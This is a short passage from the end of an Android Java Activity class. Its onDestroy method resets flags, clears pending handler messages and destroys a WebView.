            super.onBackPressed();
        }
    }

    @Override
    protected void onDestroy() {
        preparing = false;
        splashShowing = false;
        handler.removeCallbacksAndMessages(null);
        if (webView != null) webView.destroy();
        super.onDestroy();
    }
}
